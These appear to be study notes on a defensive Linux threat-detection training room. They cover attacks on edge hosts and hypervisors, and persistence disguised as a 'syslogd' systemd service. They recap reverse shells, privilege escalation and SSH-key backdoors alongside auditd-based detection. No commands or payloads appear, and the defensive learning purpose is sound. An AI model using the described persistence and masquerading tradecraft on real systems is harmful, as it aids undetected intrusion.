* **Why Hypervisors & Edge Linux Hosts Are Crown-Jewel Targets:** A single compromised edge/DMZ Linux host can bypass network segmentation or store credentials/keys used to pivot internally, while a compromised hypervisor sits below guest operating systems meaning a single foothold can disrupt dozens or hundreds of Windows workloads at once.
* **Masquerading in Persistence (`syslogd` Example):** Naming a malicious systemd unit `syslogd` exploits MITRE ATT&CK `T1036` (`Masquerading`) and `T1543.002` (`Create or Modify System Process: Systemd Service`) — blending into routine system daemons so defenders who only glance at service names miss it.
* **Oral Assessment Ready Answer (English):**
> *"Unlike automated 'Hack and Forget' cryptominers, targeted intrusions use deliberate multi-stage tradecraft including espionage by APT groups like Kimsuky persisting via fake systemd services such as `syslogd`, and ransomware targeting Linux hypervisors that host critical Windows VMs. Even in predominantly Windows shops, Linux edge servers and hypervisors are high-impact entry and pivot points, so a SOC analyst must monitor Linux logs and MITRE ATT&CK behaviors across all platforms."*



---

## Task 7: Conclusion

### 1. What You Covered Across the Room

* Through practical scenarios and real-world case studies, you examined advanced, targeted Linux intrusion chains:
* **Overcoming access constraints:** Escaping limited or non-interactive web/exploit footholds (such as TryPingMe) using reverse shells, then escalating privileges (from low-privilege service accounts to `root`).
* **Maintaining long-term persistence:** Surviving reboots and keeping access over time via cron jobs, systemd services, new/privileged user accounts, and backdoored SSH keys (while staying mindful of application-layer backdoors).
* **Adversarial objectives:** Pursuing espionage, data theft, lateral movement, and high-impact ransomware against critical infrastructure and hypervisors.



### 2. Closing Linux Threat Detection as a Blind Spot

* Many SOC teams under-monitor Linux compared to Windows, creating a dangerous visibility gap especially when exposed Linux services or hypervisors act as entry points or control layers for wider environments.
* Using `auditd`, authentication logs, process-tree correlation (`pid`/`ppid`), and file/command monitoring, you can detect full attack chains both directly on the host and centralized in a SIEM.

---

### Extra SOC / DFIR & Oral Assessment Notes

* **Full Trilogy Synthesis (Linux Threat Detection 1, 2 & 3):**
* **Room 1 (Initial Access):** Understanding how attackers break in (SSH, web apps, supply chain risks) and building baseline host awareness.
* **Room 2 (`"Hack and Forget"`):** Spotting automated, high-volume botnet/cryptominer chains via discovery spikes, staging in `/tmp`, port sweeps, and background execution (`nohup`).
* **Room 3 (Targeted Attacks):** Hunting deliberate, hands-on tradecraft reverse shells, privilege escalation (`UID` transitions), startup/account persistence (`cron`, `systemd`, `useradd`/`usermod`, `authorized_keys`), and high-stakes targets like espionage and hypervisors.


* **Oral Assessment Ready Answer (English):**
> *"Ignoring Linux telemetry leaves a major blind spot because internet-facing Linux servers and hypervisors are high-value entry points into broader environments. By combining auditd process trees (`pid`/`ppid`), file-change tracking (`openat`, `authorized_keys`, cron/systemd paths), and authentication logs both locally and in a SIEM a SOC analyst can detect targeted Linux intrusions from initial shell access through privilege escalation, persistence, and impact."*
